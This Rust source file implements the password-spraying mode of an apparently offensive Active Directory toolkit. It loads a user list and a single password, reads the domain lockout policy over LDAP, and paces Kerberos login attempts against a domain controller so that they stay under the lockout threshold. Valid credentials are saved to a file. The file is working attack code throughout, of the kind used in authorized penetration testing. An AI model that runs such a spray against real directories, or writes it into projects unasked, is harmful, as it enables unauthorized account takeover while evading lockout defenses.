use crate::{args::Args, creds, kerberos, ldap, output, recon};

pub async fn run_spray_mode(args: &Args) -> anyhow::Result<()> {
    let out = output::Output::new_with_color(false, args.no_color);
    let dc = match &args.dc {
        Some(dc) => dc.clone(),
        None => {
            out.err("--dc required for spray mode");
            std::process::exit(1);
        }
    };
    let domain = match &args.domain {
        Some(d) => d.clone(),
        None => {
            out.err("--domain required for spray mode");
            std::process::exit(1);
        }
    };
    let users_file = args.spray_users.as_ref().unwrap();
    let password = args.spray_password.as_ref().unwrap();

    let usernames: Vec<String> = std::fs::read_to_string(users_file)?
        .lines()
        .map(|l| l.trim().to_string())
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .collect();

    if usernames.is_empty() {
        out.err(&format!("No usernames loaded from {}", users_file));
        std::process::exit(1);
    }

    out.section(&format!(
        "Kerberos spray: {} user(s) | DC: {}",
        usernames.len(),
        dc
    ));

    // --- Fetch password policy before spraying ---
    let policy: Option<recon::l2::PasswordPolicy> =
        if let (Some(user), Some(pass)) = (&args.username, &args.password) {
            let mut cred = creds::Credential::new(user, pass);
            cred.domain = Some(domain.clone());
            let silent_out = output::Output::new(true);
            match ldap::connect_with_args(&dc, &cred, &domain, args).await {
                Ok(mut client) => {
                    let pol = recon::l2::get_password_policy(&mut client, &silent_out).await;
                    client.unbind().await;
                    pol
                }
                Err(_) => None,
            }
        } else {
            None
        };

    // --- Safety analysis ---
    let safety = recon::spray::analyze(policy.as_ref(), &domain, &dc, "", password, &out);

    // --- Determine effective delay ---
    let delay_ms: u64 = if args.spray_delay_secs > 0 {
        args.spray_delay_secs * 1000
    } else if safety.safe_attempts < 9999 {
        // Spread observation window over all users so the counter resets for the
        // first user by the time we finish the last one in one round.
        let obs_min = if args.spray_window > 0 {
            args.spray_window
        } else {
            safety.lockout_window_mins.unwrap_or(30)
        };
        let obs_ms = obs_min * 60 * 1000;
        let n = usernames.len() as u64;
        (obs_ms / n.max(1)).max(1000) // at least 1 second
    } else {
        0 // no lockout - no need to wait
    };

    out.finding(
        "Lockout threshold:",
        &safety
            .lockout_threshold
            .map_or("unknown".into(), |t| t.to_string()),
    );
    out.finding("Safe attempts/round:", &safety.safe_attempts.to_string());
    out.finding(
        "Delay per attempt:",
        &format!("{:.1}s", delay_ms as f64 / 1000.0),
    );
    if delay_ms > 0 {
        let round_min = delay_ms as f64 * usernames.len() as f64 / 60_000.0;
        out.finding(
            "Round duration:",
            &format!("{:.0} min for {} users", round_min, usernames.len()),
        );
        out.finding(
            "Wait between rounds:",
            &format!("{}min", safety.recommended_wait_min),
        );
    }

    if args.spray_dry_run {
        out.info("DRY RUN - no Kerberos requests sent");
        out.info(&format!(
            "First 5 targets: {}",
            usernames
                .iter()
                .take(5)
                .cloned()
                .collect::<Vec<_>>()
                .join(", ")
        ));
        if let Some(hint) = &safety.spray_command_hint {
            out.info(hint);
        }
        return Ok(());
    }

    out.info("");

    let results = kerberos::spray_kerberos(
        &dc,
        args.kerberos_port,
        &domain,
        &usernames,
        password,
        delay_ms,
    )
    .await;

    // Collect valid credentials and write to file - not to raw stderr (logs/CI safety)
    let mut hits = 0u32;
    let mut hit_lines: Vec<String> = Vec::new();
    for r in &results {
        if r.success {
            out.ok(&format!("VALID: {}", r.username));
            hit_lines.push(format!("{}:{}", r.username, password));
            hits += 1;
        } else if r.note == "password expired (may be valid!)" {
            out.warn(&format!(
                "EXPIRED: {} (may still work for LDAP)",
                r.username
            ));
        } else if args.level >= 3 {
            out.err(&format!("{}: {}", r.username, r.note));
        }
    }

    out.info("");
    out.info(&format!("Spray done: {}/{} valid", hits, usernames.len()));

    // Write found creds to file rather than printing to stderr stream
    if !hit_lines.is_empty() {
        let out_dir = args.output.as_deref().unwrap_or(".");
        let hits_path = std::path::Path::new(out_dir).join("valid_creds.txt");
        let content = hit_lines.join("\n") + "\n";
        match std::fs::write(&hits_path, &content) {
            Ok(_) => out.ok(&format!(
                "Valid credentials written to: {}",
                hits_path.display()
            )),
            Err(e) => {
                out.err(&format!(
                    "Could not write creds file: {} - printing valid usernames (passwords redacted)",
                    e
                ));
                for line in &hit_lines {
                    // only print the username part, not the password
                    if let Some(user) = line.split(':').next() {
                        out.ok(&format!("VALID: {}", user));
                    }
                }
            }
        }
    }

    if args.json {
        println!("{}", serde_json::to_string_pretty(&results.iter()
            .map(|r| serde_json::json!({ "username": r.username, "success": r.success, "note": r.note }))
            .collect::<Vec<_>>())?);
    }

    Ok(())
}
